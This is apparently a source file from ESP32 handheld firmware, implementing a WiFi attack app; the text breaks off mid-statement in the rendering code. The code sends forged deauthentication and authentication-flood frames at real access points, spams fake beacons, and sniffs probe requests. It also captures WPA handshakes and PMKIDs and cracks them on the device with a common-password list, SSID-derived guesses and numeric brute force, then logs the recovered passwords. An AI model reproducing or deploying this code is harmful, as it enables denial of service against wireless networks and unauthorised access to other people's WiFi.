#include "wifi_app.h"
#include "storage.h"
#include <WiFi.h>
#include <esp_wifi.h>
#include <mbedtls/md.h>
#include <mbedtls/pkcs5.h>
#include <cstring>
#include <cstdio>

extern Display display;
extern Storage storage;

static const char *MSG_EMPTY = "No networks";

// ---------------------------------------------------------------------------
// Promiscuous sniffer state (written from the WiFi task, read from loop)
// ---------------------------------------------------------------------------
enum SniffMode { SNIFF_NONE = 0, SNIFF_PROBE = 1, SNIFF_EAPOL = 2 };

static volatile uint8_t sSniffMode = SNIFF_NONE;
static volatile uint32_t sProbeFrames = 0;
static volatile uint8_t sProbeDevCount = 0;
static uint8_t sProbeDevs[24][6];
static volatile uint32_t sEapolFrames = 0;
static volatile bool sEapolM1 = false;
static volatile bool sEapolM2 = false;
static volatile bool sPmkid = false;

// Captured handshake / PMKID material
static uint8_t sAnonce[32];
static uint8_t sSnonce[32];
static uint8_t sMic[16];
static uint8_t sPmkidVal[16];
static uint8_t sApMac[6];
static uint8_t sStaMac[6];
static uint8_t sEapol[256];
static volatile uint16_t sEapolLen = 0;

// Common passwords tried first by the cracker (WPA: 8..63 chars)
static const char *const kCommonPwds[] = {
    "12345678", "123456789", "1234567890", "password", "password1",
    "password123", "passw0rd", "P@ssw0rd", "azertyuiop", "azerty123",
    "motdepasse", "motdepasse1", "0123456789", "11111111", "00000000",
    "88888888", "66666666", "12341234", "12344321", "12345678910",
    "wifi1234", "freewifi", "freepass", "livebox", "Livebox",
    "sfr12345", "bbox1234", "orange123", "freebox1", "admin123",
    "qwertyuiop", "chocolat", "soleil123", "bonjour123", "marseille",
    "paris7500", "doudou123", "nouveau123", "secret123", "maison123",
    "famille1", "vacances", "internet1", "monwifi12", "routeur1",
    "11223344", "10203040", "123123123", "connected", "wireless",
    "internet", "television", "telephone", "bienvenue", "salut123",
    "coucou123", "jetaime1", "iloveyou", "qwerty123", "abc12345",
    "test1234", "root1234"
};
static const int kCommonCount = sizeof(kCommonPwds) / sizeof(kCommonPwds[0]);

// Beacon spam SSIDs
static const char *const kBeaconSsids[] = {
    "Free WiFi", "FBI Surveillance Van", "Pretty Fly for a WiFi",
    "Get your own WiFi", "NSA Van 42", "404 Network",
    "Tell my WiFi love her", "Loading...", "Dropped Connection",
    "Virus.exe", "Hide your kids", "Mom use this one"
};
static const int kBeaconCount = sizeof(kBeaconSsids) / sizeof(kBeaconSsids[0]);

// ---------------------------------------------------------------------------
// Raw 802.11 helpers
// ---------------------------------------------------------------------------
static void rawStart() {
    WiFi.persistent(false);
    WiFi.mode(WIFI_STA);
    WiFi.setSleep(false);
    WiFi.disconnect();
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    esp_wifi_set_promiscuous(true);
}

static void rawStop() {
    sSniffMode = SNIFF_NONE;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
}

static void setChannel(uint8_t ch) {
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
}

// Deauthentication frame: broadcast destination, forged from the AP BSSID
static void buildDeauthFrame(uint8_t *f, const uint8_t *bssid) {
    memset(f, 0, 26);
    f[0] = 0xC0;                 // management: deauth
    memset(f + 4, 0xFF, 6);      // DA: broadcast
    memcpy(f + 10, bssid, 6);    // SA: AP
    memcpy(f + 16, bssid, 6);    // BSSID: AP
    f[24] = 7;                   // reason: class 3 frame received
}

// Authentication frame: open system request forged with a random client MAC
static void buildAuthFrame(uint8_t *f, const uint8_t *bssid, const uint8_t *sta) {
    memset(f, 0, 30);
    f[0] = 0xB0;                 // management: authentication
    memcpy(f + 4, bssid, 6);     // DA: AP
    memcpy(f + 10, sta, 6);      // SA: random client
    memcpy(f + 16, bssid, 6);    // BSSID: AP
    f[26] = 0x01;                // auth transaction sequence: 1
    // f[24..25] auth algorithm: 0 (open), f[28..29] status: 0 (success)
}

// Random locally administered (unicast) MAC address
static void randomMac(uint8_t *mac) {
    for (int i = 0; i < 6; i++) {
        mac[i] = (uint8_t)random(0, 256);
    }
    mac[0] = (uint8_t)((mac[0] & 0xFE) | 0x02);
}

// Beacon frame with SSID, channel and supported rates
static size_t buildBeaconFrame(uint8_t *f, const uint8_t *bssid, const char *ssid,
                               uint8_t ch, uint16_t seq) {
    const size_t sl = strlen(ssid);
    memset(f, 0, 72 + sl);
    f[0] = 0x80;                 // management: beacon
    memset(f + 4, 0xFF, 6);      // DA: broadcast
    memcpy(f + 10, bssid, 6);    // SA
    memcpy(f + 16, bssid, 6);    // BSSID
    f[22] = (uint8_t)((seq & 0x0F) << 4);
    f[23] = (uint8_t)(seq >> 4);
    // timestamp 24..31 = 0
    f[32] = 0x64; f[33] = 0x00;  // beacon interval: 100 ms
    f[34] = 0x01; f[35] = 0x04;  // capability: ESS
    size_t i = 36;
    f[i++] = 0x00; f[i++] = (uint8_t)sl;
    memcpy(f + i, ssid, sl); i += sl;
    f[i++] = 0x01; f[i++] = 0x08; // supported rates
    f[i++] = 0x82; f[i++] = 0x84; f[i++] = 0x8B; f[i++] = 0x96;
    f[i++] = 0x24; f[i++] = 0x30; f[i++] = 0x48; f[i++] = 0x6C;
    f[i++] = 0x03; f[i++] = 0x01; f[i++] = ch; // DS parameter set
    return i;
}

// ---------------------------------------------------------------------------
// Promiscuous callback (runs in the WiFi task, keep it short)
// ---------------------------------------------------------------------------
void WifiApp::promiscuousCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    (void)type;
    const wifi_promiscuous_pkt_t *pkt = static_cast<const wifi_promiscuous_pkt_t *>(buf);
    const uint8_t *p = pkt->payload;
    const int len = pkt->rx_ctrl.sig_len;
    const uint8_t mode = sSniffMode;

    if (mode == SNIFF_PROBE) {
        // Probe request: management frame, subtype 4
        if (len >= 24 && (p[0] & 0xFC) == 0x40) {
            sProbeFrames++;
            const uint8_t *sa = p + 10;
            const uint8_t cnt = sProbeDevCount;
            bool found = false;
            for (uint8_t i = 0; i < cnt; i++) {
                if (memcmp(sProbeDevs[i], sa, 6) == 0) {
                    found = true;
                    break;
                }
            }
            if (!found && cnt < 24) {
                memcpy(sProbeDevs[cnt], sa, 6);
                sProbeDevCount = cnt + 1;
            }
        }
    } else if (mode == SNIFF_EAPOL) {
        if (len < 60) {
            return;
        }
        // Find the LLC/SNAP header of EAPOL (ethertype 0x888E)
        for (int i = 24; i + 12 < len; i++) {
            if (p[i] == 0xAA && p[i + 1] == 0xAA && p[i + 2] == 0x03 &&
                p[i + 3] == 0x00 && p[i + 4] == 0x00 && p[i + 5] == 0x00 &&
                p[i + 6] == 0x88 && p[i + 7] == 0x8E) {
                const uint8_t *e = p + i + 8;
                if (e[1] == 3) { // EAPOL-Key
                    sEapolFrames++;
                    const uint16_t ki = (uint16_t)e[5] | ((uint16_t)e[6] << 8);
                    const uint16_t eapLen = (uint16_t)(4 + (((uint16_t)e[2] << 8) | e[3]));
                    const int frameEnd = i + 8 + eapLen;
                    if (ki & 0x0008) { // pairwise key
                        if ((ki & 0x0080) && !(ki & 0x0100)) {
                            // Message 1 (AP -> STA): ANonce, client is DA
                            memcpy(sAnonce, e + 17, 32);
                            memcpy(sStaMac, p + 4, 6);
                            sEapolM1 = true;
                        } else if ((ki & 0x0100) && !(ki & 0x0080)) {
                            // Message 2 (STA -> AP): SNonce, MIC, full frame copy
                            memcpy(sSnonce, e + 17, 32);
                            memcpy(sMic, e + 81, 16);
                            memcpy(sStaMac, p + 10, 6);
                            if (frameEnd <= len && eapLen < (int)sizeof(sEapol)) {
                                memcpy(sEapol, e, eapLen);
                                sEapolLen = eapLen;
                            }
                            sEapolM2 = true;
                        }
                    }
                    // PMKID KDE: dd 14 00 0f ac 04 + 16 bytes
                    for (int j = i + 8; j + 22 <= len; j++) {
                        if (p[j] == 0xDD && p[j + 1] == 0x14 && p[j + 2] == 0x00 &&
                            p[j + 3] == 0x0F && p[j + 4] == 0xAC && p[j + 5] == 0x04) {
                            memcpy(sPmkidVal, p + j + 6, 16);
                            sPmkid = true;
                            break;
                        }
                    }
                }
                break;
            }
        }
    }
}

// ---------------------------------------------------------------------------
// App lifecycle
// ---------------------------------------------------------------------------
void WifiApp::enter() {
    _state = ST_MENU;
    _menuSel = 0;
    _count = 0;
    _sel = 0;
    _top = 0;
    _dirty = true;
    WiFi.persistent(false);
    WiFi.mode(WIFI_OFF);
}

void WifiApp::leave() {
    rawStop();
    WiFi.scanDelete();
    WiFi.mode(WIFI_OFF);
    _dirty = false;
}

void WifiApp::formatSsid(const String &src, char *dst, size_t dstSize) {
    // Printable ASCII filter (default TFT_eSPI fonts are ASCII only).
    // On-screen column fits about 20 characters.
    size_t maxLen = dstSize - 1;
    if (maxLen > 20) {
        maxLen = 20;
    }
    size_t out = 0;
    for (size_t i = 0; i < src.length() && out < maxLen; i++) {
        char c = src[i];
        dst[out++] = (c >= 0x20 && c <= 0x7E) ? c : '?';
    }
    if (src.length() > maxLen && maxLen >= 2) {
        dst[maxLen - 2] = '.';
        dst[maxLen - 1] = '.';
        out = maxLen;
    }
    if (out == 0) {
        snprintf(dst, dstSize, "(hidden)");
        return;
    }
    dst[out] = '\0';
}

// ---------------------------------------------------------------------------
// Tools start / stop
// ---------------------------------------------------------------------------
void WifiApp::startScan(AfterScan after) {
    // Remember where to go back if the scan is cancelled
    _scanReturn = (_state == ST_TARGET_MENU) ? ST_TARGET_MENU : ST_MENU;
    rawStop();
    _afterScan = after;
    _state = ST_SCANNING;
    _count = 0;
    _sel = 0;
    _top = 0;
    _scanStartMs = millis();
    _lastSec = 0xFFFFFFFF;
    _lastDots = 0xFF;
    WiFi.persistent(false);
    WiFi.mode(WIFI_STA);
    WiFi.setSleep(false);
    WiFi.disconnect();
    WiFi.scanDelete();
    WiFi.scanNetworks(true); // asynchronous (non-blocking)
    _dirty = true;
}

void WifiApp::startDeauthTarget() {
    rawStart();
    _chan = (uint8_t)_nets[_targetIdx].channel;
    setChannel(_chan);
    _state = ST_DEAUTH_TARGET;
    _pkts = 0;
    _lastTxMs = millis();
    _lastDrawMs = millis();
    _dirty = true;
}

void WifiApp::startCapture() {
    rawStart();
    _chan = (uint8_t)_nets[_targetIdx].channel;
    setChannel(_chan);
    sEapolFrames = 0;
    sEapolM1 = false;
    sEapolM2 = false;
    sPmkid = false;
    sEapolLen = 0;
    memset(sStaMac, 0, 6);
    memcpy(sApMac, _nets[_targetIdx].bssid, 6);
    sSniffMode = SNIFF_EAPOL;
    esp_wifi_set_promiscuous_rx_cb(promiscuousCb);
    _state = ST_CAPTURE;
    _capLogged = false;
    _pkts = 0;
    _lastTxMs = millis(); // deauth timer
    _lastDrawMs = millis();
    _dirty = true;
}

void WifiApp::startDeauthAll() {
    rawStart();
    _state = ST_DEAUTH_ALL;
    _hopIdx = 0;
    _pkts = 0;
    _chan = (uint8_t)_nets[0].channel;
    setChannel(_chan);
    _lastTxMs = millis();
    _lastDrawMs = millis();
    _dirty = true;
}

void WifiApp::startAuthFlood() {
    rawStart();
    _state = ST_AUTH_FLOOD;
    _hopIdx = 0;
    _pkts = 0;
    _chan = (uint8_t)_nets[0].channel;
    setChannel(_chan);
    _lastTxMs = millis();
    _lastDrawMs = millis();
    _dirty = true;
}

void WifiApp::startBeacon() {
    rawStart();
    _state = ST_BEACON;
    _chan = 1;
    setChannel(_chan);
    _beaconIdx = 0;
    _beaconSeq = 0;
    _pkts = 0;
    _lastTxMs = millis();
    _lastHopMs = millis();
    _lastDrawMs = millis();
    _dirty = true;
}

void WifiApp::startSniffer() {
    rawStart();
    _state = ST_SNIFFER;
    _chan = 1;
    setChannel(_chan);
    sProbeFrames = 0;
    sProbeDevCount = 0;
    sSniffMode = SNIFF_PROBE;
    esp_wifi_set_promiscuous_rx_cb(promiscuousCb);
    _lastHopMs = millis();
    _lastDrawMs = millis();
    _dirty = true;
}

void WifiApp::startCrack() {
    stopAttack();
    _state = ST_CRACK;
    _crackPhase = 0;
    _crackListIdx = 0;
    _crackDerivedIdx = 0;
    _crackDerivedCount = 0;
    _crackNum = 0;
    _crackTries = 0;
    _crackFound = false;
    _crackCur[0] = '\0';
    _crackFoundPwd[0] = '\0';
    _crackStartMs = millis();
    _crackLastDrawMs = millis();

    // Use PMKID if captured, otherwise the M1+M2 handshake
    _crackUsePmkid = sPmkid && sEapolM1;
    const bool handshakeOk = sEapolM1 && sEapolM2 && sEapolLen > 96;
    _crackHaveMaterial = _crackUsePmkid || handshakeOk;

    // Build SSID-derived candidates (typical default keys)
    const char *ssid = _nets[_targetIdx].ssid;
    const size_t sl = strlen(ssid);
    auto add = [this](const char *p) {
        const size_t l = strlen(p);
        if (l >= 8 && l <= 32 && _crackDerivedCount < 20) {
            strncpy(_crackDerived[_crackDerivedCount], p, 32);
            _crackDerived[_crackDerivedCount][32] = '\0';
            _crackDerivedCount++;
        }
    };
    char buf[40];
    add(ssid);
    if (sl >= 8) {
        snprintf(buf, sizeof(buf), "%.8s", ssid);
        add(buf);
        snprintf(buf, sizeof(buf), "%s", ssid + sl - 8);
        add(buf);
        snprintf(buf, sizeof(buf), "%.8s", ssid);
        char up[40];
        for (size_t i = 0; i < strlen(buf); i++) up[i] = (char)toupper((unsigned char)buf[i]);
        up[strlen(buf)] = '\0';
        add(up);
    }
    char low[40];
    size_t k = 0;
    for (; k < sl && k < 32; k++) low[k] = (char)tolower((unsigned char)ssid[k]);
    low[k] = '\0';
    add(low);
    char up[40];
    k = 0;
    for (; k < sl && k < 32; k++) up[k] = (char)toupper((unsigned char)ssid[k]);
    up[k] = '\0';
    add(up);
    snprintf(buf, sizeof(buf), "%s1234", ssid); add(buf);
    snprintf(buf, sizeof(buf), "%s123", ssid); add(buf);
    snprintf(buf, sizeof(buf), "%s2024", ssid); add(buf);
    snprintf(buf, sizeof(buf), "%s2025", ssid); add(buf);
    snprintf(buf, sizeof(buf), "%s2026", ssid); add(buf);
    snprintf(buf, sizeof(buf), "%s1234", low); add(buf);
    snprintf(buf, sizeof(buf), "%s%s", low, low); add(buf);
    snprintf(buf, sizeof(buf), "wifi%s", low); add(buf);
}

bool WifiApp::nextCandidate(char *out, size_t outSize) {
    if (_crackPhase == 0) {
        if (_crackListIdx < (uint32_t)kCommonCount) {
            snprintf(out, outSize, "%s", kCommonPwds[_crackListIdx++]);
            return true;
        }
        _crackPhase = 1;
        _crackDerivedIdx = 0;
    }
    if (_crackPhase == 1) {
        if (_crackDerivedIdx < _crackDerivedCount) {
            snprintf(out, outSize, "%s", _crackDerived[_crackDerivedIdx++]);
            return true;
        }
        _crackPhase = 2;
        _crackNum = 0;
    }
    if (_crackNum >= 100000000UL) {
        return false;
    }
    snprintf(out, outSize, "%08lu", (unsigned long)_crackNum);
    _crackNum++;
    return true;
}

static const mbedtls_md_info_t *sha1Info() {
    return mbedtls_md_info_from_type(MBEDTLS_MD_SHA1);
}

// PMK = PBKDF2-HMAC-SHA1(password, SSID, 4096, 32 bytes)
static bool derivePmk(const char *pwd, const char *ssid, uint8_t pmk[32]) {
    mbedtls_md_context_t ctx;
    mbedtls_md_init(&ctx);
    if (mbedtls_md_setup(&ctx, mbedtls_md_info_from_type(MBEDTLS_MD_SHA1), 1) != 0) {
        mbedtls_md_free(&ctx);
        return false;
    }
    const int ret = mbedtls_pkcs5_pbkdf2_hmac(&ctx,
        (const unsigned char *)pwd, strlen(pwd),
        (const unsigned char *)ssid, strlen(ssid),
        4096, 32, pmk);
    mbedtls_md_free(&ctx);
    return ret == 0;
}

bool WifiApp::verifyCandidate(const char *pwd) {
    const size_t plen = strlen(pwd);
    if (plen < 8 || plen > 63) {
        return false;
    }
    const char *ssid = _nets[_targetIdx].ssid;
    uint8_t pmk[32];
    if (!derivePmk(pwd, ssid, pmk)) {
        return false;
    }
    const mbedtls_md_info_t *md = sha1Info();

    if (_crackUsePmkid) {
        // PMKID = HMAC-SHA1(PMK, "PMK Name" || AP MAC || STA MAC), first 16 bytes
        uint8_t msg[20];
        memcpy(msg, "PMK Name", 8);
        memcpy(msg + 8, sApMac, 6);
        memcpy(msg + 14, sStaMac, 6);
        uint8_t h[20];
        mbedtls_md_hmac(md, pmk, 32, msg, sizeof(msg), h);
        return memcmp(h, sPmkidVal, 16) == 0;
    }

    // Handshake: KCK = first 16 bytes of PRF-512(PMK, ...)
    uint8_t data[76];
    const uint8_t *a = sApMac;
    const uint8_t *s = sStaMac;
    if (memcmp(a, s, 6) <= 0) {
        memcpy(data, a, 6);
        memcpy(data + 6, s, 6);
    } else {
        memcpy(data, s, 6);
        memcpy(data + 6, a, 6);
    }
    const uint8_t *n1 = sAnonce;
    const uint8_t *n2 = sSnonce;
    if (memcmp(n1, n2, 32) <= 0) {
        memcpy(data + 12, n1, 32);
        memcpy(data + 44, n2, 32);
    } else {
        memcpy(data + 12, n2, 32);
        memcpy(data + 44, n1, 32);
    }
    uint8_t msg[128];
    const char label[] = "Pairwise key expansion";
    const size_t ll = sizeof(label) - 1;
    memcpy(msg, label, ll);
    msg[ll] = 0x00;
    memcpy(msg + ll + 1, data, 76);
    msg[ll + 1 + 76] = 0x01;
    const size_t msgLen = ll + 1 + 76 + 1;
    uint8_t kck[20];
    mbedtls_md_hmac(md, pmk, 32, msg, msgLen, kck);

    // MIC = HMAC-SHA1(KCK, EAPOL frame with MIC field zeroed), first 16 bytes
    const size_t elen = sEapolLen;
    if (elen < 97 || elen > sizeof(sEapol)) {
        return false;
    }
    uint8_t eap[256];
    memcpy(eap, sEapol, elen);
    memset(eap + 81, 0, 16);
    uint8_t mic[20];
    mbedtls_md_hmac(md, kck, 16, eap, elen, mic);
    return memcmp(mic, sMic, 16) == 0;
}

void WifiApp::stopAttack() {
    rawStop();
    WiFi.mode(WIFI_OFF);
}

// ---------------------------------------------------------------------------
// Update (non-blocking)
// ---------------------------------------------------------------------------
void WifiApp::update() {
    const uint32_t now = millis();

    switch (_state) {
    case ST_SCANNING: {
        const uint32_t elapsedMs = now - _scanStartMs;
        const uint32_t sec = elapsedMs / 1000;
        const uint8_t dots = static_cast<uint8_t>((elapsedMs / 400) % 4);
        if (sec != _lastSec || dots != _lastDots) {
            _lastSec = sec;
            _lastDots = dots;
            _dirty = true;
        }

        const int result = WiFi.scanComplete();
        if (result == WIFI_SCAN_RUNNING) {
            return;
        }
        if (result == WIFI_SCAN_FAILED || result < 0) {
            WiFi.scanDelete();
            _state = ST_SCAN_LIST;
            _count = 0;
            _dirty = true;
            return;
        }

        int n = 0;
        for (int i = 0; i < result && n < MAX_NETS; i++) {
            formatSsid(WiFi.SSID(i), _nets[n].ssid, sizeof(_nets[n].ssid));
            const uint8_t *b = WiFi.BSSID(i);
            if (b != nullptr) {
                memcpy(_nets[n].bssid, b, 6);
            } else {
                memset(_nets[n].bssid, 0, 6);
            }
            _nets[n].channel = (int8_t)WiFi.channel(i);
            if (_nets[n].channel < 1 || _nets[n].channel > 13) {
                _nets[n].channel = 1; // guard against invalid channel
            }
            _nets[n].rssi = WiFi.RSSI(i);
            n++;
        }
        WiFi.scanDelete();

        // Sort descending by RSSI (insertion sort)
        for (int i = 1; i < n; i++) {
            WifiNetworkView key = _nets[i];
            int j = i - 1;
            while (j >= 0 && _nets[j].rssi < key.rssi) {
                _nets[j + 1] = _nets[j];
                j--;
            }
            _nets[j + 1] = key;
        }

        _count = n;
        _sel = 0;
        _top = 0;
        Serial.printf("[WIFI] scan: %d networks\n", n);
        storage.log("SCAN %d networks", n);
        for (int i = 0; i < n; i++) {
            storage.log("AP %s %02X:%02X:%02X:%02X:%02X:%02X ch%d %lddBm",
                        _nets[i].ssid,
                        _nets[i].bssid[0], _nets[i].bssid[1], _nets[i].bssid[2],
                        _nets[i].bssid[3], _nets[i].bssid[4], _nets[i].bssid[5],
                        (int)_nets[i].channel, (long)_nets[i].rssi);
        }
        if (_afterScan == AFTER_DEAUTH_ALL && n > 0) {
            startDeauthAll();
        } else if (_afterScan == AFTER_AUTH_FLOOD && n > 0) {
            startAuthFlood();
        } else {
            _state = ST_SCAN_LIST;
            _dirty = true;
        }
        break;
    }

    case ST_DEAUTH_TARGET: {
        if (now - _lastTxMs >= 15) {
            _lastTxMs = now;
            uint8_t f[26];
            buildDeauthFrame(f, _nets[_targetIdx].bssid);
            if (esp_wifi_80211_tx(WIFI_IF_STA, f, 26, true) == ESP_OK) {
                _pkts++;
            }
        }
        if (now - _lastDrawMs >= 250) {
            _lastDrawMs = now;
            _dirty = true;
        }
        break;
    }

    case ST_CAPTURE: {
        // Auto-log once a usable capture is complete
        if (!_capLogged && ((sEapolM1 && sEapolM2) || (sPmkid && sEapolM1))) {
            _capLogged = true;
            storage.log("CAPTURE %s M1=%d M2=%d PMKID=%d",
                        _nets[_targetIdx].ssid,
                        sEapolM1 ? 1 : 0, sEapolM2 ? 1 : 0, sPmkid ? 1 : 0);
        }
        if (now - _lastTxMs >= 400) {
            _lastTxMs = now;
            uint8_t f[26];
            buildDeauthFrame(f, _nets[_targetIdx].bssid);
            if (esp_wifi_80211_tx(WIFI_IF_STA, f, 26, true) == ESP_OK) {
                _pkts++;
            }
        }
        if (now - _lastDrawMs >= 250) {
            _lastDrawMs = now;
            _dirty = true;
        }
        break;
    }

    case ST_CRACK: {
        if (!_crackFound && _crackHaveMaterial) {
            const uint32_t t0 = millis();
            char cand[16];
            while (millis() - t0 < 20) {
                if (!nextCandidate(cand, sizeof(cand))) {
                    break;
                }
                strncpy(_crackCur, cand, sizeof(_crackCur) - 1);
                _crackCur[sizeof(_crackCur) - 1] = '\0';
                _crackTries++;
                if (verifyCandidate(cand)) {
                    _crackFound = true;
                    strncpy(_crackFoundPwd, cand, 32);
                    _crackFoundPwd[32] = '\0';
                    Serial.printf("[WIFI] password found: %s\n", _crackFoundPwd);
                    storage.log("FOUND %s pwd=%s", _nets[_targetIdx].ssid, _crackFoundPwd);
                    break;
                }
            }
        }
        if (now - _crackLastDrawMs >= 300) {
            _crackLastDrawMs = now;
            _dirty = true;
        }
        break;
    }

    case ST_DEAUTH_ALL: {
        if (_count <= 0) {
            stopAttack();
            _state = ST_MENU;
            _dirty = true;
            break;
        }
        if (now - _lastTxMs >= 120) {
            _lastTxMs = now;
            const int idx = _hopIdx % _count;
            const uint8_t ch = (uint8_t)_nets[idx].channel;
            if (ch != _chan) {
                _chan = ch;
                setChannel(ch);
            }
            uint8_t f[26];
            buildDeauthFrame(f, _nets[idx].bssid);
            for (int k = 0; k < 2; k++) {
                if (esp_wifi_80211_tx(WIFI_IF_STA, f, 26, true) == ESP_OK) {
                    _pkts++;
                }
            }
            _hopIdx = (_hopIdx + 1) % _count;
        }
        if (now - _lastDrawMs >= 250) {
            _lastDrawMs = now;
            _dirty = true;
        }
        break;
    }

    case ST_AUTH_FLOOD: {
        if (_count <= 0) {
            stopAttack();
            _state = ST_MENU;
            _dirty = true;
            break;
        }
        if (now - _lastTxMs >= 12) {
            _lastTxMs = now;
            const int idx = _hopIdx % _count;
            const uint8_t ch = (uint8_t)_nets[idx].channel;
            if (ch != _chan) {
                _chan = ch;
                setChannel(ch);
            }
            for (int k = 0; k < 4; k++) {
                uint8_t sta[6];
                randomMac(sta);
                uint8_t f[30];
                buildAuthFrame(f, _nets[idx].bssid, sta);
                if (esp_wifi_80211_tx(WIFI_IF_STA, f, 30, true) == ESP_OK) {
                    _pkts++;
                }
            }
            _hopIdx = (_hopIdx + 1) % _count;
        }
        if (now - _lastDrawMs >= 250) {
            _lastDrawMs = now;
            _dirty = true;
        }
        break;
    }

    case ST_BEACON: {
        if (now - _lastHopMs >= 300) {
            _lastHopMs = now;
            _chan = (uint8_t)((_chan % 13) + 1);
            setChannel(_chan);
        }
        if (now - _lastTxMs >= 4) {
            _lastTxMs = now;
            const uint8_t bssid[6] = {0x02, 0x4B, 0x52, 0x41, 0x58, (uint8_t)(0x10 + _beaconIdx)};
            uint8_t f[96];
            const size_t len = buildBeaconFrame(f, bssid, kBeaconSsids[_beaconIdx], _chan, _beaconSeq);
            if (esp_wifi_80211_tx(WIFI_IF_STA, f, (int)len, true) == ESP_OK) {
                _pkts++;
            }
            _beaconSeq++;
            _beaconIdx++;
            if (_beaconIdx >= kBeaconCount) {
                _beaconIdx = 0;
            }
        }
        if (now - _lastDrawMs >= 250) {
            _lastDrawMs = now;
            _dirty = true;
        }
        break;
    }

    case ST_SNIFFER: {
        if (now - _lastHopMs >= 350) {
            _lastHopMs = now;
            _chan = (uint8_t)((_chan % 13) + 1);
            setChannel(_chan);
        }
        if (now - _lastDrawMs >= 400) {
            _lastDrawMs = now;
            _dirty = true;
        }
        break;
    }

    default:
        break;
    }
}

// ---------------------------------------------------------------------------
// Inputs
// ---------------------------------------------------------------------------
void WifiApp::onRotate(int32_t delta) {
    if (delta == 0) {
        return;
    }
    if (_state == ST_MENU) {
        int sel = _menuSel + delta;
        if (sel < 0) sel = 0;
        if (sel > 4) sel = 4;
        if (sel != _menuSel) {
            _menuSel = sel;
            _dirty = true;
        }
    } else if (_state == ST_SCAN_LIST) {
        if (_count <= 0) {
            return;
        }
        int sel = _sel + delta;
        if (sel < 0) sel = 0;
        if (sel > _count - 1) sel = _count - 1;
        if (sel == _sel) {
            return;
        }
        _sel = sel;
        if (_sel < _top) {
            _top = _sel;
        }
        if (_sel >= _top + WIFI_ROWS) {
            _top = _sel - WIFI_ROWS + 1;
        }
        if (_top > _count - WIFI_ROWS) {
            _top = _count > WIFI_ROWS ? _count - WIFI_ROWS : 0;
        }
        if (_top < 0) _top = 0;
        _dirty = true;
    } else if (_state == ST_TARGET_MENU) {
        int sel = _targetSel + delta;
        if (sel < 0) sel = 0;
        if (sel > 3) sel = 3;
        if (sel != _targetSel) {
            _targetSel = sel;
            _dirty = true;
        }
    }
}

void WifiApp::onSelect() {
    switch (_state) {
    case ST_MENU:
        if (_menuSel == 0) {
            startScan(AFTER_LIST);
        } else if (_menuSel == 1) {
            startScan(AFTER_DEAUTH_ALL); // fresh list, then attack
        } else if (_menuSel == 2) {
            startScan(AFTER_AUTH_FLOOD); // fresh list, then attack
        } else if (_menuSel == 3) {
            startBeacon();
        } else {
            startSniffer();
        }
        break;

    case ST_SCAN_LIST:
        if (_count > 0) {
            _targetIdx = _sel;
            _targetSel = 0;
            _state = ST_TARGET_MENU;
            _dirty = true;
        } else {
            startScan(AFTER_LIST);
        }
        break;

    case ST_TARGET_MENU:
        if (_targetSel == 0) {
            startDeauthTarget();
        } else if (_targetSel == 1) {
            startCapture();
        } else if (_targetSel == 2) {
            startCrack();
        } else {
            startScan(AFTER_LIST);
        }
        break;

    case ST_DEAUTH_TARGET:
    case ST_CAPTURE:
    case ST_CRACK:
        stopAttack();
        _state = ST_TARGET_MENU;
        _dirty = true;
        break;

    case ST_DEAUTH_ALL:
    case ST_AUTH_FLOOD:
    case ST_BEACON:
    case ST_SNIFFER:
        stopAttack();
        _state = ST_MENU;
        _dirty = true;
        break;

    default:
        break;
    }
}

bool WifiApp::onBack() {
    switch (_state) {
    case ST_MENU:
        return true; // close the app

    case ST_SCANNING:
        WiFi.scanDelete();
        WiFi.mode(WIFI_OFF);
        _state = _scanReturn;
        _dirty = true;
        return false;

    case ST_SCAN_LIST:
        _state = ST_MENU;
        _dirty = true;
        return false;

    case ST_TARGET_MENU:
        _state = ST_SCAN_LIST;
        _dirty = true;
        return false;

    case ST_DEAUTH_TARGET:
    case ST_CAPTURE:
    case ST_CRACK:
        stopAttack();
        _state = ST_TARGET_MENU;
        _dirty = true;
        return false;

    case ST_DEAUTH_ALL:
    case ST_AUTH_FLOOD:
    case ST_BEACON:
    case ST_SNIFFER:
        stopAttack();
        _state = ST_MENU;
        _dirty = true;
        return false;

    default:
        return false;
    }
}

// ---------------------------------------------------------------------------
// Rendering
// ---------------------------------------------------------------------------
void WifiApp::render() {
    _dirty = false;
    char l1[48];
    char l2[48];
    char l3[48];

    switch (_state) {
    case ST_MENU:
        display.drawWifiMenu(_menuSel);
        break;

    case ST_SCANNING:
        display.drawWifiScanning(_lastSec, _lastDots);
        break;

    case ST_SCAN_LIST:
        if (_count > 0) {
            display.drawWifiList(_nets, _count, _sel, _top);
        } else {
            display.drawWifiMessage(MSG_EMPTY);
        }
        break;

    case ST_TARGET_MENU:
        display.drawWifiTargetMenu(_nets[_targetIdx].ssid, _targetSel);
        break;

    case ST_DEAUTH_TARGET:
        snprintf(l1, sizeof(l1), "Target: %s", _nets[_targetIdx].ssid);
        snprintf(l2, sizeof(l2), "Channel: %d", (int)_chan);
        snprintf(l3, sizeof(l3), "Packets: %lu", (unsigned long)_pkts);
        display.drawInfoScreen("Deauth", l1, l2, l3, "OK=stop  Top=back");
        break;

    case ST_CAPTURE:
        snprintf(l1, sizeof(l1), "Target: %s", _nets[_targetIdx].ssid);
        snprintf(l2, sizeof(l2), "M1:%c M2:%c PMKID:%c",
                 sEapolM1 ? 'Y' : '-', sEapolM2 ? 'Y' : '-', sPmkid ? 'Y' : '-');
        snprintf(l3, sizeof(l3), "EAPOL:%lu  Deauth:%lu",
                 (unsigned long)sEapolFrames, (unsigned long)_pkts);
        display.drawInfoScreen("Capture WPA", l1, l2, l3, "OK=stop  Top=back");
        break;

    case ST_CRACK: {
        snprintf(l1, sizeof(l1), "Target: %s", _nets[_targetIdx].ssid);
        if (!_crackHaveMaterial) {
            snprintf(l2, sizeof(l2), "No capture data");
            snprintf(l3, sizeof(l3), "Run Capture WPA first");
        } else if (_crackFound) {
            snprintf(l2, sizeof(l2), "Method: %s", _crackUsePmkid ? "PMKID" : "handshake");
            snprintf(l3, sizeof(l3), "PWD: %s", _crackFoundPwd);
        } else {
            const uint32_t dt = millis() - _crackStartMs;
            const uint32_t rate = dt > 0 ? (uint32_t)((uint64_t)_crackTries * 1000ULL / dt) : 0;
            snprintf(l2, sizeof(l2), "Tries: %lu (%lu/s)",
